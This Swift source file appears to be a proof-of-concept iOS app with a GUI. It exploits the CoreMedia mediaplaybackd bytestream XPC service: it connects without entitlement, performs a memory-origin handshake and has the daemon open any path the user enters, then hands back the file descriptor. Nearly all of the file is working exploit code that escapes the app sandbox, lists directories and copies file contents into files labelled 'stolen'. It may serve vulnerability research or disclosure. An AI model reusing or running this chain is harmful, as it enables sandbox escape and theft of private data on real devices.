//
//  ContentView.swift — CoreMedia PoC (interactive GUI, matching the shipped IPA)
//  GUI: Target path input + Run + Run Log + Clear + Export result.
//  The exploit chain is parameterised: runChain(targetPath:onLog:).
//
import Foundation
import SwiftUI
import UIKit
import Darwin

private let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first!
private let t0 = Date()

private final class EHBox {
    var desc = ""
    var seen = false
}

// MARK: - Interactive GUI
struct ContentView: View {
    @State private var targetPath = ""
    @State private var status = "Ready"
    @State private var isRunning = false
    @State private var logText = ""
    @State private var showExport = false
    @State private var exportURL: URL? = nil
    @State private var showSheet = false

    var body: some View {
        ScrollView {
            VStack(alignment: .leading, spacing: 14) {
                Text("CoreMedia PoC").font(.title3).fontWeight(.semibold)
                Text(status).font(.footnote).foregroundColor(.secondary)
                Text("Target path").font(.caption).foregroundColor(.secondary)
                TextField("Enter target path", text: $targetPath)
                    .textFieldStyle(.roundedBorder)
                    .autocapitalization(.none).disableAutocorrection(true)
                Button(action: runTapped) {
                    Text(isRunning ? "Running..." : "Run").frame(maxWidth: .infinity)
                }
                .buttonStyle(.borderedProminent).disabled(isRunning)
                HStack {
                    Text("Run Log").font(.headline)
                    Spacer()
                    Button("Clear") { logText = ""; showExport = false }
                        .font(.footnote).foregroundColor(.red)
                }
                Text(logText.isEmpty ? "Log output will appear here." : logText)
                    .font(.system(.caption2, design: .monospaced))
                    .frame(maxWidth: .infinity, minHeight: 280, alignment: .topLeading)
                    .padding(10).background(Color(.secondarySystemBackground)).cornerRadius(10)
                Button(action: exportTapped) {
                    Text("Export result").frame(maxWidth: .infinity)
                }
                .buttonStyle(.bordered).disabled(!showExport)
            }
            .padding()
        }
        .sheet(isPresented: $showSheet) {
            if let u = exportURL { ActivityView(activityItems: [u]) }
        }
    }

    private func runTapped() {
        guard !isRunning else { return }
        let p = targetPath.trimmingCharacters(in: .whitespacesAndNewlines)
        guard p.hasPrefix("/") else {
            appendLog("Invalid target: enter an absolute file or directory path")
            status = "Ready"; return
        }
        isRunning = true; status = "Running..."; showExport = false
        let path = p
        DispatchQueue.global(qos: .userInitiated).async {
            runChain(targetPath: path) { line in
                DispatchQueue.main.async { self.appendLog(line) }
            }
            DispatchQueue.main.async {
                self.isRunning = false; self.status = "Done"; self.showExport = true
                self.exportURL = writeExportFile()
                self.showSheet = (self.exportURL != nil)
            }
        }
    }
    private func appendLog(_ s: String) {
        let el = String(format: "%+.0fs", Date().timeIntervalSince(t0))
        logText += "[\(el)] \(s)\n"
    }
    private func exportTapped() { showSheet = (exportURL != nil) }
    private func writeExportFile() -> URL? {
        let u = docs.appendingPathComponent("wave4_export_\(Int(Date().timeIntervalSince1970)).txt")
        try? ("CoreMedia PoC — " + targetPath + "\n\n" + logText).write(to: u, atomically: true, encoding: .utf8)
        return u
    }
}

struct ActivityView: UIViewControllerRepresentable {
    let activityItems: [Any]
    func makeUIViewController(context: Context) -> UIActivityViewController {
        UIActivityViewController(activityItems: activityItems, applicationActivities: nil)
    }
    func updateUIViewController(_ ui: UIActivityViewController, context: Context) {}
}

// MARK: - Parameterised exploit chain
private func runChain(targetPath: String, onLog: @escaping (String) -> Void) {
    func logLine(_ s: String) { onLog(s) }
    logLine("=== CoreMedia bytestream PoC ===")
    logLine("device=\(UIDevice.current.model) os=\(UIDevice.current.systemVersion) pid=\(getpid())")
    logLine("Opening target path: \(targetPath)")

// Step 1 — resolve symbols.
    guard let cm = dlopen("/System/Library/Frameworks/CoreMedia.framework/CoreMedia", RTLD_NOW | RTLD_LOCAL) else {
        logLine("FAIL dlopen CoreMedia"); logLine("=== END ==="); return
    }
    let rtld = UnsafeMutableRawPointer(bitPattern: -2)
    guard let pBasic = dlsym(cm, "FigXPCCreateBasicMessage"),
          let pBegin = dlsym(cm, "FigMemoryOriginBeginEstablishingMemoryRecipientByFillingInXPCMessage1"),
          let pComp  = dlsym(cm, "FigMemoryOriginCompleteEstablishingMemoryRecipientUsingXPCMessage2"),
          let pRecip = dlsym(cm, "FigMemoryRecipientCreateWithXPCMessage1AndUpdateXPCMessage2"),
          let pSetURL = dlsym(cm, "FigXPCMessageSetCFURL"),
          let pConnCreate = dlsym(rtld, "xpc_connection_create_mach_service"),
          let pSetEH = dlsym(rtld, "xpc_connection_set_event_handler"),
          let pResume = dlsym(rtld, "xpc_connection_resume"),
          let pSendReply = dlsym(rtld, "xpc_connection_send_message_with_reply"),
          let pVal = dlsym(rtld, "xpc_dictionary_get_value"),
          let pU64 = dlsym(rtld, "xpc_dictionary_get_uint64"),
          let pSetU64 = dlsym(rtld, "xpc_dictionary_set_uint64"),
          let pDupFd = dlsym(rtld, "xpc_dictionary_dup_fd"),
          let pGetData = dlsym(rtld, "xpc_dictionary_get_data"),
          let pI64 = dlsym(rtld, "xpc_dictionary_get_int64"),
          let pSetI64 = dlsym(rtld, "xpc_dictionary_set_int64"),
          let pDesc = dlsym(rtld, "xpc_copy_description"),
          let pType = dlsym(rtld, "xpc_get_type"),
          let pTypeName = dlsym(rtld, "xpc_type_get_name"),
          let pRetain = dlsym(rtld, "xpc_retain"),
          let pRel = dlsym(rtld, "xpc_release") else {
        logLine("FAIL dlsym missing symbol"); logLine("=== END ==="); return
    }

    typealias FBasic = @convention(c) (UInt32, UInt64, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int32
    typealias FBegin = @convention(c) (UnsafeMutableRawPointer?) -> Int32
    typealias FComp = @convention(c) (OpaquePointer?, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int32
    typealias FRecip = @convention(c) (OpaquePointer?, UnsafeMutableRawPointer?, UnsafePointer<CChar>?, UnsafeMutablePointer<UnsafeMutableRawPointer?>?) -> Int32
    typealias FSetURL = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>, UnsafeRawPointer?) -> Int32
    typealias FConnCreate = @convention(c) (UnsafePointer<CChar>, UnsafeMutableRawPointer?, UInt64) -> UnsafeMutableRawPointer?
    typealias FSetEH = @convention(c) (UnsafeMutableRawPointer?, AnyObject) -> Void
    typealias FResume = @convention(c) (UnsafeMutableRawPointer?) -> Void
    typealias FSendReply = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?, UnsafeMutableRawPointer?, AnyObject) -> Void
    typealias FVal = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> OpaquePointer?
    typealias FU64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> UInt64
    typealias FSetU64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>, UInt64) -> Void
    typealias FDupFd = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> Int32
    typealias FGetData = @convention(c) (OpaquePointer?, UnsafePointer<CChar>, UnsafeMutablePointer<Int>?) -> UnsafeRawPointer?
    typealias FI64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>) -> Int64
    typealias FSetI64 = @convention(c) (OpaquePointer?, UnsafePointer<CChar>, Int64) -> Void
    typealias FDesc = @convention(c) (OpaquePointer?) -> UnsafeMutablePointer<CChar>?
    typealias FType = @convention(c) (OpaquePointer?) -> OpaquePointer?
    typealias FTypeName = @convention(c) (OpaquePointer?) -> UnsafePointer<CChar>?
    typealias FRetain = @convention(c) (OpaquePointer?) -> Void
    typealias FRel = @convention(c) (OpaquePointer?) -> Void

    let fBasic = unsafeBitCast(pBasic, to: FBasic.self)
    let fBegin = unsafeBitCast(pBegin, to: FBegin.self)
    let fComp = unsafeBitCast(pComp, to: FComp.self)
    let fRecip = unsafeBitCast(pRecip, to: FRecip.self)
    let fSetURL = unsafeBitCast(pSetURL, to: FSetURL.self)
    let fConnCreate = unsafeBitCast(pConnCreate, to: FConnCreate.self)
    let fSetEH = unsafeBitCast(pSetEH, to: FSetEH.self)
    let fResume = unsafeBitCast(pResume, to: FResume.self)
    let fSendReply = unsafeBitCast(pSendReply, to: FSendReply.self)
    let fVal = unsafeBitCast(pVal, to: FVal.self)
    let fU64 = unsafeBitCast(pU64, to: FU64.self)
    let fSetU64 = unsafeBitCast(pSetU64, to: FSetU64.self)
    let fDupFd = unsafeBitCast(pDupFd, to: FDupFd.self)
    let fGetData = unsafeBitCast(pGetData, to: FGetData.self)
    let fI64 = unsafeBitCast(pI64, to: FI64.self)
    let fSetI64 = unsafeBitCast(pSetI64, to: FSetI64.self)
    let fDesc = unsafeBitCast(pDesc, to: FDesc.self)
    let fType = unsafeBitCast(pType, to: FType.self)
    let fTypeName = unsafeBitCast(pTypeName, to: FTypeName.self)
    let fRetain = unsafeBitCast(pRetain, to: FRetain.self)
    let fRel = unsafeBitCast(pRel, to: FRel.self)

    func desc(_ o: OpaquePointer?) -> String {
        guard let o = o, let c = fDesc(o) else { return "nil" }
        defer { free(c) }
        return String(cString: c).replacingOccurrences(of: "\n", with: " ")
    }
    func typeName(_ o: OpaquePointer?) -> String {
        guard let o = o, let t = fType(o), let n = fTypeName(t) else { return "?" }
        return String(cString: n)
    }

    // Step 2 — connect (no entitlement required).
    guard let conn = "com.apple.coremedia.mediaplaybackd.bytestream.xpc".withCString({ fConnCreate($0, nil, 0) }) else {
        logLine("FAIL xpc_connection_create"); logLine("=== END ==="); return
    }
    let ehBox = EHBox()
    let eh: @convention(block) (UnsafeMutableRawPointer?) -> Void = { obj in
        guard let obj = obj else { return }
        ehBox.desc = "\(typeName(OpaquePointer(obj))): \(String(desc(OpaquePointer(obj)).prefix(200)))"
        ehBox.seen = true
    }
    fSetEH(conn, eh as AnyObject)
    fResume(conn)
    logLine("STEP2 connected to mediaplaybackd.bytestream.xpc")

    func send(_ m: UnsafeMutableRawPointer?) -> (OpaquePointer?, String) {
        guard let m = m else { return (nil, "nil") }
        let sem = DispatchSemaphore(value: 0)
        var out: OpaquePointer? = nil
        var tn = "?"
        let hb: @convention(block) (UnsafeMutableRawPointer?) -> Void = { obj in
            guard let obj = obj else { sem.signal(); return }
            tn = typeName(OpaquePointer(obj))
            if tn == "dictionary" || tn == "error" {
                fRetain(OpaquePointer(obj))
                out = OpaquePointer(obj)
            }
            sem.signal()
        }
        fSendReply(conn, m, nil, hb as AnyObject)
        if sem.wait(timeout: .now() + 8) != .success { return (nil, "timeout-8s") }
        return (out, tn)
    }

    // Step 3 — memory-origin handshake.
    var rp1Msg: UnsafeMutableRawPointer? = nil
    if fBasic(0x2e727031, 0, &rp1Msg) == 0, let m1 = rp1Msg {           // '.rp1'
        let (r1, t1) = send(m1)
        logLine("STEP3 '.rp1' reply=\(t1)")
        fRel(OpaquePointer(m1))
        if let r1 = r1, t1 == "dictionary" {
            var rp2Msg: UnsafeMutableRawPointer? = nil
            if fBasic(0x2e727032, 0, &rp2Msg) == 0, let m2 = rp2Msg {   // '.rp2'
                var recip: UnsafeMutableRawPointer? = nil
                let cr = "mconf".withCString { fRecip(r1, m2, $0, &recip) }
                let (r2, t2) = send(m2)
                logLine("STEP3 '.rp2' recipSt=\(cr) reply=\(t2)")
                if let r2 = r2 { fRel(r2) }
                fRel(OpaquePointer(m2))
            }
            fRel(r1)
        }
    }
    var orgMsg: UnsafeMutableRawPointer? = nil
    if fBasic(0x2e6f7267, 0, &orgMsg) == 0, let om = orgMsg {           // '.org'
        let bg = fBegin(om)
        let (or, ot) = send(om)
        logLine("STEP3 '.org' beginSt=\(bg) reply=\(ot)")
        if let or = or {
            if ot == "dictionary" {
                var origin: UnsafeMutableRawPointer? = nil
                let cp = fComp(or, &origin)
                logLine("STEP3 '.org' completeSt=\(cp) origin=\(origin != nil)")
            } else {
                logLine("STEP3 '.org' non-dict: \(String(desc(or).prefix(300)))")
            }
            fRel(or)
        }
        fRel(OpaquePointer(om))
    }

    // fd handling: read out the stolen bytes / enumerate directories.
    func takeFd(_ tag: String, fd: Int32) {
        var st = stat()
        let fs = fstat(fd, &st)
        if fs == 0 && (st.st_mode & 0o170000) == 0o040000 {             // directory
            if let dp = fdopendir(fd) {
                var names: [String] = []
                while let de = readdir(dp) {
                    let n = withUnsafePointer(to: de.pointee.d_name) { p in
                        p.withMemoryRebound(to: CChar.self, capacity: 1024) { String(cString: $0) }
                    }
                    names.append(n)
                    if names.count >= 120 { break }
                }
                closedir(dp)
                logLine("DIR-LIST[\(tag)] entries=\(names.count) sorted=\(names.sorted().joined(separator: ","))")
            }
            return
        }
        var head = [UInt8](repeating: 0, count: 64)
        let got = pread(fd, &head, 64, 0)
        var hex = ""
        if got > 0 { hex = head.prefix(Int(got)).map { String(format: "%02x", $0) }.joined() }
        let size = (fs == 0) ? Int64(st.st_size) : Int64(-1)
        logLine("STOLEN[\(tag)] fd=\(fd) size=\(size) uid=\(fs == 0 ? st.st_uid : 0) mode=\(fs == 0 ? String(st.st_mode, radix: 8) : "?") head64=\(hex)")
        if size > 0 && size <= 8_000_000 {
            var buf = [UInt8](repeating: 0, count: Int(size))
            let full = pread(fd, &buf, buf.count, 0)
            if full > 0 {
                let out = docs.appendingPathComponent("wave4_stolen_\(tag).bin")
                try? Data(buf.prefix(full)).write(to: out)
                logLine("EXFIL[\(tag)] \(full)B -> Documents/wave4_stolen_\(tag).bin")
            }
        }
        close(fd)
    }

    // 'Curl' probe: let the daemon open `path` and hand back the fd.
    func probe(_ tag: String, _ path: String) {
        let cfURL = URL(fileURLWithPath: path) as CFURL
        var msg: UnsafeMutableRawPointer? = nil
        guard fBasic(0x4375726c, 0, &msg) == 0, let m = msg else {       // 'Curl'
            logLine("PROBE[\(tag)] basic-msg failed"); return
        }
        _ = fSetURL(m, "CreationURL", Unmanaged.passUnretained(cfURL).toOpaque())
        fSetU64(OpaquePointer(m), "FileOpenOptions", 0)
        let (rp, rt) = send(m)
        fRel(OpaquePointer(m))
        guard rt == "dictionary", let rp = rp else {
            logLine("PROBE[\(tag)] type=\(rt)"); if let rp = rp { fRel(rp) }; return
        }
        guard let details = fVal(rp, "ByteStreamDetails") else {
            let err = fI64(rp, ".ErrorReturn")
            logLine("DENIED[\(tag)] err=\(err) desc=\(String(desc(rp).prefix(400)))")
            fRel(rp); return
        }
        let oid = fU64(details, "ObjectID")
        let len = fU64(details, "EntireLength")
        logLine("STREAM[\(tag)] oid=\(oid) len=\(len) dpid=\(fU64(details, "ServerPID")) path=\(path)")
        let fd = fDupFd(details, "FileDescriptor")
        if fd >= 0 { takeFd(tag, fd: fd) } else { logLine("STREAM[\(tag)] no fd in details") }

        // 'read' opcode — returns data directly on iOS <= 26.5 (harmless error on 27.0).
        var mR: UnsafeMutableRawPointer? = nil
        if fBasic(0x72656164, oid, &mR) == 0, let mR = mR {
            fSetI64(OpaquePointer(mR), "Offset", 0)
            fSetI64(OpaquePointer(mR), "Length", 64)
            let (rr, rtr) = send(mR)
            if rtr == "dictionary", let rr = rr {
                var dlen = 0
                if let dp = fGetData(rr, "BasicDataPointer", &dlen), dlen > 0 {
                    let bp = dp.assumingMemoryBound(to: UInt8.self)
                    var hex = ""
                    for i in 0..<min(dlen, 64) { hex += String(format: "%02x", bp[i]) }
                    logLine("READ[\(tag)] n=\(fI64(rr, "NumBytesRead")) len=\(dlen) head64=\(hex)")
                    try? Data(bytes: dp, count: min(dlen, 4096))
                        .write(to: docs.appendingPathComponent("wave4_read_\(tag).bin"))
                } else {
                    logLine("READ[\(tag)] n=\(fI64(rr, "NumBytesRead")) no-data \(String(desc(rr).prefix(200)))")
                }
                fRel(rr)
            } else {
                if let rr = rr { logLine("READ[\(tag)] err \(String(desc(rr).prefix(200)))"); fRel(rr) }
                else { logLine("READ[\(tag)] type=\(rtr)") }
            }
            fRel(OpaquePointer(mR))
        }

        // close the stream server-side
        var mD: UnsafeMutableRawPointer? = nil
        if fBasic(0x646f6f6d, oid, &mD) == 0, let mD = mD {
            let (rd, _) = send(mD)
            if let rd = rd { fRel(rd) }
            fRel(OpaquePointer(mD))
        }
        fRel(rp)
    }


    // Control — the app's own sandbox refuses these same paths (errno 1 EPERM),
    // proving the daemon-opened fd is the actual access vector.
    func directOpenControl(_ tag: String, _ path: String) {
        errno = 0
        let fd = open(path, O_RDONLY)
        if fd >= 0 {
            var st = stat()
            _ = fstat(fd, &st)
            logLine("CTRL[\(tag)] direct-open OK (unexpected) size=\(st.st_size)")
            close(fd)
        } else {
            logLine("CTRL[\(tag)] direct-open DENIED errno=\(errno) (\(String(cString: strerror(errno))))")
        }
    }


    directOpenControl("target", targetPath)
    probe("target", targetPath)
    logLine("=== END ===")
}
